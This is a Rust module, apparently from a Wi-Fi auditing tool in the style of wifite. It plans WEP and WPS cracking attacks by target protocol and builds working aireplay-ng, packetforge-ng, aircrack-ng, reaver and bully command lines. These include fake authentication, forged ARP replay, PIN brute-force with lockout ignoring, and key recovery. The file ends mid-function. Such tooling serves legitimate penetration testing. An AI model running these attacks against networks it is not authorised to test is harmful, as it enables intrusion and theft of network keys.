//! Wifite-style attack catalog, protocol-aware selection planner and runners
//! for WEP (airodump-ng / aireplay-ng / packetforge-ng / aircrack-ng) and WPS
//! (reaver / bully) audits.
//!
//! The WPA/WPA2 PMKID + 4-way handshake attacks live in `external_audit`
//! (hcxdumptool/hcxpcapngtool/bettercap) and `audit` (native Rust engine).
//! This module supplies the planning layer that picks compatible attacks by
//! target protocol (with include/exclude overrides, like wifite's
//! `--wep-attacks` / `--no-pmkid` / `--no-wps` flags) and the external tool
//! orchestration for WEP and WPS.

use crate::error::AetherError;
use crate::network::external_audit;
use log::{debug, info};
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::HashSet;
use std::io::{BufRead, BufReader, Read};
use std::path::{Path, PathBuf};
use std::process::{Child, Command, ExitStatus, Stdio};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

// ─────────────────────────────────────────────────
// Attack IDs / catalog
// ─────────────────────────────────────────────────

pub const WPS_PIXIE: &str = "wps_pixie";
pub const WPS_PIN: &str = "wps_pin";
pub const PMKID: &str = "pmkid";
pub const HANDSHAKE: &str = "handshake";
pub const ARP_REPLAY: &str = "arp_replay";
pub const FRAGMENTATION: &str = "fragmentation";
pub const CHOPCHOP: &str = "chopchop";
pub const CAFFE_LATTE: &str = "caffe_latte";
pub const P0841: &str = "p0841";
pub const HIRTE: &str = "hirte";

/// Normalize wifite-style attack names / CLI aliases to canonical ids.
pub fn canonical_attack_id(input: &str) -> Option<String> {
    let normalized = input.trim().to_ascii_lowercase().replace(['-', ' '], "_");
    let id = match normalized.as_str() {
        "wps_pixie" | "wps_pixie_dust" | "pixie" | "pixie_dust" | "pixiedust" => WPS_PIXIE,
        "wps_pin" | "wps_pin_bruteforce" | "wps_pin_brute_force" | "pin" | "pin_bruteforce"
        | "pin_brute_force" | "wps_pin_attack" => WPS_PIN,
        "pmkid" | "pmkid_capture" | "pmkid_attack" => PMKID,
        "handshake" | "4way" | "4_way" | "four_way" | "wpa_handshake" | "4way_handshake"
        | "four_way_handshake" => HANDSHAKE,
        "arp_replay" | "arpreplay" | "arp" | "replay" => ARP_REPLAY,
        "fragmentation" | "fragment" | "fragment_replay" => FRAGMENTATION,
        "chopchop" | "chop_chop" => CHOPCHOP,
        "caffe_latte" | "caffelatte" | "caffe" | "caffelatte_attack" => CAFFE_LATTE,
        "p0841" | "p_0841" | "0841" => P0841,
        "hirte" | "cfrag" | "hirte_cfrag" => HIRTE,
        _ => return None,
    };
    Some(id.to_string())
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct AttackDefinition {
    pub id: String,
    pub name: String,
    /// `wep` | `wpa` | `wps`
    pub group: String,
    /// Human-readable protocol family (`WEP`, `WPA/WPA2`, `WPS`).
    pub protocol: String,
    pub description: String,
    /// Tool(s) wifite calls under the hood for this attack.
    pub tool: String,
    pub requires_client: bool,
    /// Part of the automatic protocol-based plan (wifite default order).
    pub default_enabled: bool,
    /// Execution priority (lower runs first).
    pub order: u32,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AttackCatalog {
    pub attacks: Vec<AttackDefinition>,
}

pub fn attack_catalog() -> AttackCatalog {
    let def = |id: &str,
               name: &str,
               group: &str,
               protocol: &str,
               description: &str,
               tool: &str,
               requires_client: bool,
               order: u32| AttackDefinition {
        id: id.to_string(),
        name: name.to_string(),
        group: group.to_string(),
        protocol: protocol.to_string(),
        description: description.to_string(),
        tool: tool.to_string(),
        requires_client,
        default_enabled: true,
        order,
    };
    let mut attacks = vec![
        // WPS first (wifite: Pixie-Dust -> null PIN -> PIN brute-force), then
        // PMKID + handshake for WPA/WPA2 targets when WPS isn't available.
        def(
            WPS_PIXIE,
            "Pixie Dust",
            "wps",
            "WPS",
            "Offline WPS PIN recovery exploiting weak RNG (pixiewps) in certain chipsets.",
            "reaver -K / bully --pixiewps",
            false,
            10,
        ),
        def(
            WPS_PIN,
            "WPS PIN Brute-force",
            "wps",
            "WPS",
            "Online WPS PIN guessing; automatically runs after Pixie Dust fails.",
            "reaver / bully",
            false,
            20,
        ),
        def(
            PMKID,
            "PMKID Capture",
            "wpa",
            "WPA/WPA2",
            "Client-less PMKID capture from the AP's first EAPOL-Key response — hashcat mode 22000.",
            "hcxdumptool + hcxpcapngtool",
            false,
            30,
        ),
        def(
            HANDSHAKE,
            "4-Way Handshake",
            "wpa",
            "WPA/WPA2",
            "Deauth a client, sniff the reconnection 4-way handshake, validate and crack with hashcat.",
            "hcxdumptool / native + hcxpcapngtool + tshark",
            false,
            40,
        ),
        // WEP order matches wifite: replay, fragment, chopchop, caffelatte, p0841, hirte.
        def(
            ARP_REPLAY,
            "ARP Replay",
            "wep",
            "WEP",
            "Replay ARP traffic to make the AP emit fresh IVs for offline aircrack-ng.",
            "airodump-ng + aireplay-ng --arpreplay + aircrack-ng",
            false,
            50,
        ),
        def(
            FRAGMENTATION,
            "Fragmentation",
            "wep",
            "WEP",
            "Recover PRNG keystream from fragmented packets, forge an ARP packet and replay it.",
            "aireplay-ng --fragment + packetforge-ng",
            false,
            51,
        ),
        def(
            CHOPCHOP,
            "ChopChop",
            "wep",
            "WEP",
            "Decrypt one packet byte-by-byte to recover keystream, forge an ARP packet and replay it.",
            "aireplay-ng --chopchop + packetforge-ng",
            false,
            52,
        ),
        def(
            CAFFE_LATTE,
            "Caffe-Latte",
            "wep",
            "WEP",
            "Solicit an encrypted ARP response from an associated client to generate IVs.",
            "aireplay-ng --caffe-latte",
            true,
            53,
        ),
        def(
            P0841,
            "P0841 ARP Injection",
            "wep",
            "WEP",
            "ARP replay using the 0841 ARP header trick to speed up IV collection.",
            "aireplay-ng --arpreplay -p 0841",
            false,
            54,
        ),
        def(
            HIRTE,
            "Hirte (CFRAG)",
            "wep",
            "WEP",
            "Fragmented ARP attack against an associated client to generate IVs.",
            "aireplay-ng --cfrag",
            true,
            55,
        ),
    ];
    attacks.sort_by_key(|a| a.order);
    AttackCatalog { attacks }
}

pub fn attack_name_for(id: &str) -> String {
    attack_catalog()
        .attacks
        .into_iter()
        .find(|a| a.id == id)
        .map(|a| a.name)
        .unwrap_or_else(|| id.to_string())
}

// ─────────────────────────────────────────────────
// Protocol classification / selection planner
// ─────────────────────────────────────────────────

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum TargetProtocol {
    Wep,
    Wpa,
    Wpa3,
    Open,
    Enterprise,
    Unknown,
}

impl TargetProtocol {
    /// Classify a beacon `security` string (as produced by the packet sniffer:
    /// Open, WEP, WPA, WPA2, WPA2/WPA3, WPA3, WPA2-Ent, ...).
    pub fn parse(security: Option<&str>) -> Self {
        let s = security.unwrap_or("").trim().to_ascii_lowercase();
        if s.is_empty() {
            return TargetProtocol::Unknown;
        }
        if s.contains("wep") {
            return TargetProtocol::Wep;
        }
        if s.contains("-ent")
            || s.contains("enterprise")
            || s.contains("802.1x")
            || s.contains("eap")
        {
            return TargetProtocol::Enterprise;
        }
        if s.contains("wpa3") {
            // WPA2/WPA3 transition mode still accepts WPA2 PMKID/handshake attacks.
            if s.contains("wpa2") || s.contains("wpa/") {
                return TargetProtocol::Wpa;
            }
            return TargetProtocol::Wpa3;
        }
        if s.contains("wpa") {
            return TargetProtocol::Wpa;
        }
        if s.contains("open") || s.contains("owe") {
            return TargetProtocol::Open;
        }
        TargetProtocol::Unknown
    }

    pub fn as_str(&self) -> &'static str {
        match self {
            TargetProtocol::Wep => "wep",
            TargetProtocol::Wpa => "wpa",
            TargetProtocol::Wpa3 => "wpa3",
            TargetProtocol::Open => "open",
            TargetProtocol::Enterprise => "enterprise",
            TargetProtocol::Unknown => "unknown",
        }
    }

    pub fn label(&self) -> &'static str {
        match self {
            TargetProtocol::Wep => "WEP",
            TargetProtocol::Wpa => "WPA/WPA2",
            TargetProtocol::Wpa3 => "WPA3",
            TargetProtocol::Open => "Open",
            TargetProtocol::Enterprise => "WPA-Enterprise",
            TargetProtocol::Unknown => "Unknown",
        }
    }
}

fn default_true() -> bool {
    true
}

/// Wifite-like include/exclude selection.
///
/// `auto_select = true` (default): start from the protocol's default attack
/// list, add any explicitly included attacks, remove excluded attacks.
/// `auto_select = false`: run only the explicitly included attacks (still
/// filtered by protocol compatibility).
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct AttackSelection {
    #[serde(default = "default_true")]
    pub auto_select: bool,
    #[serde(default)]
    pub include: Vec<String>,
    #[serde(default)]
    pub exclude: Vec<String>,
}

impl Default for AttackSelection {
    fn default() -> Self {
        Self {
            auto_select: true,
            include: Vec::new(),
            exclude: Vec::new(),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PlannedAttack {
    pub id: String,
    pub name: String,
    pub group: String,
    pub tool: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SkippedAttack {
    pub id: String,
    pub name: String,
    pub reason: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AttackPlan {
    pub protocol: String,
    pub protocol_label: String,
    pub wps_advertised: bool,
    pub attacks: Vec<PlannedAttack>,
    pub skipped: Vec<SkippedAttack>,
    pub summary: String,
    pub note: Option<String>,
}

/// Default attack order by protocol (mirrors wifite's `AttackAll.attack_single`
/// + `parse_wep_attacks`).
pub fn default_attack_ids(protocol: TargetProtocol, wps_advertised: bool) -> Vec<&'static str> {
    match protocol {
        TargetProtocol::Wep => vec![
            ARP_REPLAY,
            FRAGMENTATION,
            CHOPCHOP,
            CAFFE_LATTE,
            P0841,
            HIRTE,
        ],
        TargetProtocol::Wpa => {
            if wps_advertised {
                vec![WPS_PIXIE, WPS_PIN, PMKID, HANDSHAKE]
            } else {
                vec![PMKID, HANDSHAKE]
            }
        }
        // Pure WPA3 cannot be captured offline with PSK attacks; PMKID/handshake
        // are only useful in WPA2/WPA3 transition mode (note emitted below).
        TargetProtocol::Wpa3 | TargetProtocol::Unknown => vec![PMKID, HANDSHAKE],
        TargetProtocol::Open | TargetProtocol::Enterprise => Vec::new(),
    }
}

pub fn attack_compatible(id: &str, protocol: TargetProtocol) -> bool {
    match id {
        ARP_REPLAY | FRAGMENTATION | CHOPCHOP | CAFFE_LATTE | P0841 | HIRTE => {
            protocol == TargetProtocol::Wep
        }
        PMKID | HANDSHAKE => matches!(
            protocol,
            TargetProtocol::Wpa | TargetProtocol::Wpa3 | TargetProtocol::Unknown
        ),
        WPS_PIXIE | WPS_PIN => matches!(
            protocol,
            TargetProtocol::Wpa | TargetProtocol::Wpa3 | TargetProtocol::Unknown
        ),
        _ => false,
    }
}

pub fn build_attack_plan(
    protocol: TargetProtocol,
    wps_advertised: bool,
    selection: &AttackSelection,
) -> AttackPlan {
    let catalog = attack_catalog();
    let include: HashSet<String> = selection
        .include
        .iter()
        .filter_map(|raw| canonical_attack_id(raw))
        .collect();
    let exclude: HashSet<String> = selection
        .exclude
        .iter()
        .filter_map(|raw| canonical_attack_id(raw))
        .collect();
    let defaults = default_attack_ids(protocol, wps_advertised);

    let mut planned: Vec<PlannedAttack> = Vec::new();
    let mut skipped: Vec<SkippedAttack> = Vec::new();

    for def in &catalog.attacks {
        let is_default = defaults.iter().any(|d| *d == def.id);
        let explicitly_included = include.contains(&def.id);
        if selection.auto_select {
            if !is_default && !explicitly_included {
                continue;
            }
        } else if !explicitly_included {
            continue;
        }

        if exclude.contains(&def.id) {
            if is_default || explicitly_included {
                skipped.push(SkippedAttack {
                    id: def.id.clone(),
                    name: def.name.clone(),
                    reason: "excluded by user".into(),
                });
            }
            continue;
        }

        if !attack_compatible(&def.id, protocol) {
            skipped.push(SkippedAttack {
                id: def.id.clone(),
                name: def.name.clone(),
                reason: format!("incompatible with {} target", protocol.label()),
            });
            continue;
        }

        planned.push(PlannedAttack {
            id: def.id.clone(),
            name: def.name.clone(),
            group: def.group.clone(),
            tool: def.tool.clone(),
        });
    }

    // Report unknown ids supplied by the UI so typos are visible instead of silent.
    let mut unknown_reported: HashSet<String> = HashSet::new();
    for raw in selection.include.iter().chain(selection.exclude.iter()) {
        if canonical_attack_id(raw).is_none() && unknown_reported.insert(raw.clone()) {
            skipped.push(SkippedAttack {
                id: raw.clone(),
                name: raw.clone(),
                reason: "unknown attack id".into(),
            });
        }
    }

    let summary = if planned.is_empty() {
        "No compatible attacks selected".to_string()
    } else {
        planned
            .iter()
            .map(|a| a.name.clone())
            .collect::<Vec<_>>()
            .join(" → ")
    };

    let mut note = match protocol {
        TargetProtocol::Open => {
            Some("Target is Open — no encryption attack applies.".to_string())
        }
        TargetProtocol::Enterprise => Some(
            "WPA-Enterprise (802.1X) needs credential capture and is not supported by PSK/WPS attacks."
                .to_string(),
        ),
        TargetProtocol::Wpa3 => Some(
            "WPA3-SAE offline capture is not supported; PMKID/4-way handshake only apply to WPA2/transition-mode targets."
                .to_string(),
        ),
        TargetProtocol::Unknown => Some(
            "Target security is unknown — defaulting to WPA PMKID + 4-way handshake. Pick the protocol manually if known."
                .to_string(),
        ),
        _ => None,
    };
    if protocol == TargetProtocol::Wpa
        && !wps_advertised
        && planned
            .iter()
            .any(|a| a.id == WPS_PIXIE || a.id == WPS_PIN)
    {
        let extra = "WPS was not observed in the beacon; WPS attacks only run because they were explicitly included.";
        note = Some(match note {
            Some(existing) => format!("{} {}", existing, extra),
            None => extra.to_string(),
        });
    }

    AttackPlan {
        protocol: protocol.as_str().to_string(),
        protocol_label: protocol.label().to_string(),
        wps_advertised,
        attacks: planned,
        skipped,
        summary,
        note,
    }
}

// ─────────────────────────────────────────────────
// Option structs
// ─────────────────────────────────────────────────

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct WepOptions {
    /// aireplay-ng injection rate (`-x`).
    pub pps: u32,
    /// Minimum IV count before aircrack-ng runs while capturing.
    pub iv_threshold: u32,
    /// Per-attack budget before saving IVs for offline cracking.
    pub timeout_secs: u64,
    /// Restart aircrack-ng after this many seconds if IVs are still growing.
    pub crack_restart_secs: u64,
    /// Restart aireplay-ng after this many seconds with no new IVs (0 = never).
    pub stale_restart_secs: u64,
}

impl Default for WepOptions {
    fn default() -> Self {
        Self {
            pps: 600,
            iv_threshold: 10_000,
            timeout_secs: 600,
            crack_restart_secs: 30,
            stale_restart_secs: 11,
        }
    }
}

impl WepOptions {
    pub fn normalized(&self) -> Self {
        Self {
            pps: self.pps.clamp(1, 2000),
            iv_threshold: self.iv_threshold.clamp(500, 1_000_000),
            timeout_secs: self.timeout_secs.clamp(10, 7200),
            crack_restart_secs: self.crack_restart_secs.clamp(5, 600),
            stale_restart_secs: self.stale_restart_secs.min(120),
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct WpsOptions {
    /// `auto` | `reaver` | `bully`
    pub tool: String,
    /// Pixie Dust timeout before falling back to online PIN brute-force.
    pub pixie_timeout_secs: u64,
    /// Keep going even if the AP reports WPS lockout/rate limiting.
    pub ignore_locks: bool,
}

impl Default for WpsOptions {
    fn default() -> Self {
        Self {
            tool: "auto".into(),
            pixie_timeout_secs: 300,
            ignore_locks: false,
        }
    }
}

impl WpsOptions {
    pub fn normalized(&self) -> Self {
        let tool = match self.tool.trim().to_ascii_lowercase().as_str() {
            "reaver" => "reaver",
            "bully" => "bully",
            _ => "auto",
        };
        Self {
            tool: tool.to_string(),
            pixie_timeout_secs: self.pixie_timeout_secs.clamp(10, 3600),
            ignore_locks: self.ignore_locks,
        }
    }
}

// ─────────────────────────────────────────────────
// Progress / outcome payloads
// ─────────────────────────────────────────────────

#[derive(Debug, Clone, Default)]
pub struct AttackProgress {
    pub phase: String,
    pub message: String,
    pub progress: f32,
    pub attempt: Option<u32>,
    pub ivs: Option<u32>,
    pub clients: Vec<String>,
    pub pcap_path: Option<String>,
    pub hash_file: Option<String>,
    pub ivs_path: Option<String>,
    pub pin: Option<String>,
    pub psk: Option<String>,
    pub key_hex: Option<String>,
    pub key_ascii: Option<String>,
    pub messages_seen: Vec<u8>,
    pub pmkid: Option<String>,
}

#[derive(Debug, Clone, Default)]
pub struct AttackOutcome {
    pub attack_id: String,
    pub attack_name: String,
    pub success: bool,
    pub message: String,
    pub key_hex: Option<String>,
    pub key_ascii: Option<String>,
    pub wps_pin: Option<String>,
    pub wps_psk: Option<String>,
    pub pcap_path: Option<String>,
    pub hash_file: Option<String>,
    pub ivs_path: Option<String>,
    pub ivs_count: Option<u32>,
    pub pmkid: Option<String>,
    pub validated: Option<bool>,
    pub validator: Option<String>,
}

impl AttackOutcome {
    pub fn failure(attack_id: &str, message: impl Into<String>) -> Self {
        Self {
            attack_id: attack_id.to_string(),
            attack_name: attack_name_for(attack_id),
            success: false,
            message: message.into(),
            ..Default::default()
        }
    }
}

// ─────────────────────────────────────────────────
// Process management helpers
// ─────────────────────────────────────────────────

fn strip_ansi(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '\u{1b}' {
            if matches!(chars.peek(), Some('[')) {
                chars.next();
                for next in chars.by_ref() {
                    if next.is_ascii_alphabetic() {
                        break;
                    }
                }
            }
        } else {
            out.push(c);
        }
    }
    out
}

fn append_log(log: &Arc<Mutex<String>>, text: &str) {
    if let Ok(mut buf) = log.lock() {
        buf.push_str(text);
        if buf.len() > 131_072 {
            let mut start = buf.len().saturating_sub(98_304);
            while start < buf.len() && !buf.is_char_boundary(start) {
                start += 1;
            }
            buf.drain(..start);
        }
    }
}

fn spawn_log_reader<R: Read + Send + 'static>(
    reader: R,
    log: Arc<Mutex<String>>,
) -> std::thread::JoinHandle<()> {
    std::thread::spawn(move || {
        let mut reader = BufReader::new(reader);
        let mut line = String::new();
        loop {
            line.clear();
            match reader.read_line(&mut line) {
                Ok(0) => break,
                Ok(_) => append_log(&log, &line),
                Err(_) => break,
            }
        }
    })
}

/// Child process with merged stdout/stderr capture, graceful SIGTERM→SIGKILL
/// shutdown and automatic cleanup on drop.
pub(crate) struct ManagedChild {
    child: Child,
    log: Arc<Mutex<String>>,
    stdout_thread: Option<std::thread::JoinHandle<()>>,
    stderr_thread: Option<std::thread::JoinHandle<()>>,
}

impl ManagedChild {
    pub(crate) fn spawn(cmd: &mut Command, label: &str) -> Result<Self, AetherError> {
        cmd.stdin(Stdio::null())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        let mut child = cmd.spawn().map_err(|e| AetherError::CommandFailed {
            command: label.to_string(),
            detail: format!(
                "Failed to start {} (is it installed and on PATH?): {}",
                label, e
            ),
        })?;
        let log = Arc::new(Mutex::new(String::new()));
        let stdout_thread = child
            .stdout
            .take()
            .map(|r| spawn_log_reader(r, Arc::clone(&log)));
        let stderr_thread = child
            .stderr
            .take()
            .map(|r| spawn_log_reader(r, Arc::clone(&log)));
        Ok(Self {
            child,
            log,
            stdout_thread,
            stderr_thread,
        })
    }

    pub(crate) fn try_wait(&mut self) -> std::io::Result<Option<ExitStatus>> {
        self.child.try_wait()
    }

    pub(crate) fn snapshot(&self) -> String {
        self.log.lock().map(|s| s.clone()).unwrap_or_default()
    }

    pub(crate) fn tail(&self, max_chars: usize) -> String {
        let clean = strip_ansi(&self.snapshot()).trim().to_string();
        let count = clean.chars().count();
        if count <= max_chars {
            clean
        } else {
            clean
                .chars()
                .skip(count - max_chars)
                .collect::<String>()
                .trim()
                .to_string()
        }
    }

    #[cfg(unix)]
    fn signal(&self, signal: i32) {
        unsafe {
            libc::kill(self.child.id() as i32, signal);
        }
    }

    #[cfg(not(unix))]
    fn signal(&self, _signal: i32) {}

    pub(crate) fn terminate(&mut self, grace: Duration) -> Option<ExitStatus> {
        if let Ok(Some(status)) = self.child.try_wait() {
            return Some(status);
        }
        #[cfg(unix)]
        self.signal(libc::SIGTERM);
        #[cfg(not(unix))]
        {
            let _ = self.child.kill();
        }
        let deadline = Instant::now() + grace;
        loop {
            match self.child.try_wait() {
                Ok(Some(status)) => return Some(status),
                Ok(None) => {
                    if Instant::now() >= deadline {
                        let _ = self.child.kill();
                        return self.child.wait().ok();
                    }
                    std::thread::sleep(Duration::from_millis(20));
                }
                Err(_) => return None,
            }
        }
    }

    pub(crate) fn join_readers(&mut self) {
        if let Some(handle) = self.stdout_thread.take() {
            let _ = handle.join();
        }
        if let Some(handle) = self.stderr_thread.take() {
            let _ = handle.join();
        }
    }
}

impl Drop for ManagedChild {
    fn drop(&mut self) {
        let _ = self.terminate(Duration::from_millis(250));
        self.join_readers();
    }
}

fn command_from_args(args: &[String]) -> Command {
    let mut cmd = Command::new(&args[0]);
    cmd.args(&args[1..]);
    cmd
}

fn tail_text(log: &str, max_chars: usize) -> String {
    let clean = strip_ansi(log).trim().to_string();
    let count = clean.chars().count();
    if count <= max_chars {
        clean
    } else {
        clean
            .chars()
            .skip(count - max_chars)
            .collect::<String>()
            .trim()
            .to_string()
    }
}

/// Run a command to completion with a timeout, returning (success, output).
fn run_simple(
    args: &[String],
    cwd: Option<&Path>,
    timeout: Duration,
) -> Result<(bool, String), AetherError> {
    let mut cmd = command_from_args(args);
    if let Some(dir) = cwd {
        cmd.current_dir(dir);
    }
    let label = args.first().map(String::as_str).unwrap_or("command");
    let mut child = ManagedChild::spawn(&mut cmd, label)?;
    let deadline = Instant::now() + timeout;
    let success = loop {
        match child.try_wait() {
            Ok(Some(status)) => break status.success(),
            Ok(None) => {
                if Instant::now() >= deadline {
                    child.terminate(Duration::from_millis(200));
                    break false;
                }
                std::thread::sleep(Duration::from_millis(40));
            }
            Err(_) => break false,
        }
    };
    child.join_readers();
    let log = child.snapshot();
    Ok((success, log))
}

pub(crate) fn sleep_until_or_stop(duration: Duration, stop_flag: &AtomicBool) {
    let deadline = Instant::now() + duration;
    while Instant::now() < deadline && !stop_flag.load(Ordering::Relaxed) {
        let remaining = deadline.saturating_duration_since(Instant::now());
        std::thread::sleep(remaining.min(Duration::from_millis(40)));
    }
}

// ─────────────────────────────────────────────────
// Command builders: WEP (airodump-ng / aireplay-ng / packetforge-ng / aircrack-ng)
// ─────────────────────────────────────────────────

pub fn build_airodump_command(
    interface: &str,
    bssid: &str,
    channel: Option<u16>,
    output_prefix: &str,
) -> Vec<String> {
    let mut args = vec![
        "airodump-ng".to_string(),
        interface.to_string(),
        "--background".into(),
        "1".into(),
        "-a".into(),
        "-w".into(),
        output_prefix.to_string(),
        "--write-interval".into(),
        "1".into(),
    ];
    if let Some(ch) = channel.filter(|&c| c > 0) {
        args.push("-c".into());
        args.push(ch.to_string());
    }
    args.extend([
        "--bssid".into(),
        bssid.to_string(),
        "--output-format".into(),
        "ivs,csv".into(),
    ]);
    args
}

/// One-shot fake authentication (`aireplay-ng -1 0 -a BSSID -T 3 [-e SSID]`).
pub fn build_fakeauth_command(
    interface: &str,
    bssid: &str,
    essid: Option<&str>,
) -> Vec<String> {
    let mut args = vec![
        "aireplay-ng".to_string(),
        "-1".into(),
        "0".into(),
        "-a".into(),
        bssid.to_string(),
        "-T".into(),
        "3".into(),
    ];
    if let Some(essid) = essid.filter(|s| !s.trim().is_empty()) {
        args.push("-e".into());
        args.push(essid.to_string());
    }
    args.push(interface.to_string());
    args
}

/// Continuous fake authentication keeper (wifite `Aireplay(target, 'fakeauth')`).
pub fn build_fakeauth_keeper_command(
    interface: &str,
    bssid: &str,
    essid: Option<&str>,
) -> Vec<String> {
    let mut args = vec![
        "aireplay-ng".to_string(),
        "--ignore-negative-one".into(),
        "--fakeauth".into(),
        "30".into(),
        "-Q".into(),
        "-a".into(),
        bssid.to_string(),
    ];
    if let Some(essid) = essid.filter(|s| !s.trim().is_empty()) {
        args.push("-e".into());
        args.push(essid.to_string());
    }
    args.push(interface.to_string());
    args
}

/// Build an `aireplay-ng` command for a WEP attack (ported from wifite's
/// `Aireplay.get_aireplay_command`). `forged_replay` is the replay step after
/// ChopChop/Fragmentation produces a `.xor` keystream and `packetforge-ng`
/// forges `forged.cap`.
pub fn build_aireplay_command(
    interface: &str,
    bssid: &str,
    attack_id: &str,
    pps: u32,
    client_mac: Option<&str>,
    replay_file: Option<&str>,
) -> Result<Vec<String>, String> {
    let normalized = attack_id
        .trim()
        .to_ascii_lowercase()
        .replace(['-', ' '], "_");
    let mut args = vec!["aireplay-ng".to_string(), "--ignore-negative-one".into()];
    let pps = pps.to_string();

    if normalized == "forged_replay" || normalized == "forgedreplay" {
        let client = client_mac.ok_or_else(|| {
            "Forged ARP replay requires a client/authenticated station MAC (-h).".to_string()
        })?;
        let replay = replay_file
            .ok_or_else(|| "Forged ARP replay requires a forged .cap packet (-r).".to_string())?;
        args.extend([
            "--arpreplay".into(),
            "-b".into(),
            bssid.to_string(),
            "-h".into(),
            client.to_string(),
            "-r".into(),
            replay.to_string(),
            "-F".into(),
            "-x".into(),
            pps,
            interface.to_string(),
        ]);
        return Ok(args);
    }

    let canonical = canonical_attack_id(attack_id)
        .ok_or_else(|| format!("Unknown WEP attack '{}'.", attack_id))?;
    match canonical.as_str() {
        ARP_REPLAY => {
            args.extend([
                "--arpreplay".into(),
                "-b".into(),
                bssid.to_string(),
                "-x".into(),
                pps,
            ]);
            if let Some(client) = client_mac {
                args.push("-h".into());
                args.push(client.to_string());
            }
        }
        CHOPCHOP => {
            args.extend([
                "--chopchop".into(),
                "-b".into(),
                bssid.to_string(),
                "-x".into(),
                pps,
                "-F".into(),
            ]);
            if let Some(client) = client_mac {
                args.push("-h".into());
                args.push(client.to_string());
            }
        }
        FRAGMENTATION => {
            args.extend([
                "--fragment".into(),
                "-b".into(),
                bssid.to_string(),
                "-x".into(),
                pps,
                "-m".into(),
                "100".into(),
                "-F".into(),
            ]);
            if let Some(client) = client_mac {
                args.push("-h".into());
                args.push(client.to_string());
            }
        }
        CAFFE_LATTE => {
            let client = client_mac.ok_or_else(|| {
                "Caffe-Latte requires an associated client (or successful fake-auth) MAC."
                    .to_string()
            })?;
            args.extend([
                "--caffe-latte".into(),
                "-b".into(),
                bssid.to_string(),
                "-h".into(),
                client.to_string(),
            ]);
        }
        P0841 => {
            args.extend([
                "--arpreplay".into(),
                "-b".into(),
                bssid.to_string(),
                "-c".into(),
                "ff:ff:ff:ff:ff:ff".into(),
                "-x".into(),
                pps,
                "-F".into(),
                "-p".into(),
                "0841".into(),
            ]);
            if let Some(client) = client_mac {
                args.push("-h".into());
                args.push(client.to_string());
            }
        }
        HIRTE => {
            let client = client_mac.ok_or_else(|| {
                "Hirte (--cfrag) requires an associated client (or successful fake-auth) MAC."
                    .to_string()
            })?;
            args.extend(["--cfrag".into(), "-h".into(), client.to_string()]);
        }
        other => return Err(format!("'{}' is not a WEP aireplay attack.", other)),
    }
    args.push(interface.to_string());
    Ok(args)
}

/// `packetforge-ng -0 -a BSSID -h CLIENT -k 192.168.1.2 -l 192.168.1.100 -y xor -w forged.cap`.
pub fn build_packetforge_command(
    interface: &str,
    bssid: &str,
    client_mac: &str,
    xor_file: &str,
    out_file: &str,
) -> Vec<String> {
    vec![
        "packetforge-ng".into(),
        "-0".into(),
        "-a".into(),
        bssid.to_string(),
        "-h".into(),
        client_mac.to_string(),
        "-k".into(),
        "192.168.1.2".into(),
        "-l".into(),
        "192.168.1.100".into(),
        "-y".into(),
        xor_file.to_string(),
        "-w".into(),
        out_file.to_string(),
        interface.to_string(),
    ]
}

pub fn build_aircrack_wep_command(key_out: &str, ivs_file: &str) -> Vec<String> {
    vec![
        "aircrack-ng".into(),
        "-a".into(),
        "1".into(),
        "-l".into(),
        key_out.to_string(),
        ivs_file.to_string(),
    ]
}

// ─────────────────────────────────────────────────
// Command builders: WPS (reaver / bully)
// ─────────────────────────────────────────────────

pub fn build_reaver_command(
    interface: &str,
    bssid: &str,
    channel: Option<u16>,
    pixie: bool,
    ignore_locks: bool,
    session_file: Option<&str>,
) -> Vec<String> {
    let mut args = vec![
        "reaver".to_string(),
        "--interface".into(),
        interface.to_string(),
        "--bssid".into(),
        bssid.to_string(),
    ];
    if let Some(ch) = channel.filter(|&c| c > 0) {
        args.push("--channel".into());
        args.push(ch.to_string());
    }
    args.extend(["-vv".into(), "-N".into()]);
    if pixie {
        args.push("-K".into());
    }
    if ignore_locks {
        args.push("-L".into());
    }
    if let Some(session) = session_file.filter(|s| !s.trim().is_empty()) {
        args.push("-s".into());
        args.push(session.to_string());
    }
    args
}

pub fn build_bully_command(
    interface: &str,
    bssid: &str,
    channel: Option<u16>,
    pixie: bool,
    ignore_locks: bool,
) -> Vec<String> {
    let mut args = vec![
        "bully".to_string(),
        "--bssid".into(),
        bssid.to_string(),
    ];
    if let Some(ch) = channel.filter(|&c| c > 0) {
        args.push("--channel".into());
        args.push(ch.to_string());
    }
    args.extend([
        "--force".into(),
        "-v".into(),
        "4".into(),
        "--nofcs".into(),
    ]);
    if pixie {
        args.push("--pixiewps".into());
    }
    if ignore_locks {
        args.push("-L".into());
    }
    args.push(interface.to_string());
    args
}

// ─────────────────────────────────────────────────
// Parsers
// ─────────────────────────────────────────────────

/// Stats parsed from an `airodump-ng` CSV file for one target BSSID.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct AirodumpStats {
    pub found: bool,
    pub channel: Option<i32>,
    pub privacy: String,
    pub cipher: String,
    pub essid: String,
    pub ivs: u32,
    pub clients: Vec<String>,
}

fn split_csv_line(line: &str) -> Vec<String> {
    let mut fields = Vec::new();
    let mut cur = String::new();
    let mut in_quotes = false;
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        match c {
            '"' => {
                if in_quotes && chars.peek() == Some(&'"') {
                    chars.next();
                    cur.push('"');
                } else {
                    in_quotes = !in_quotes;
                }
            }
            ',' if !in_quotes => {
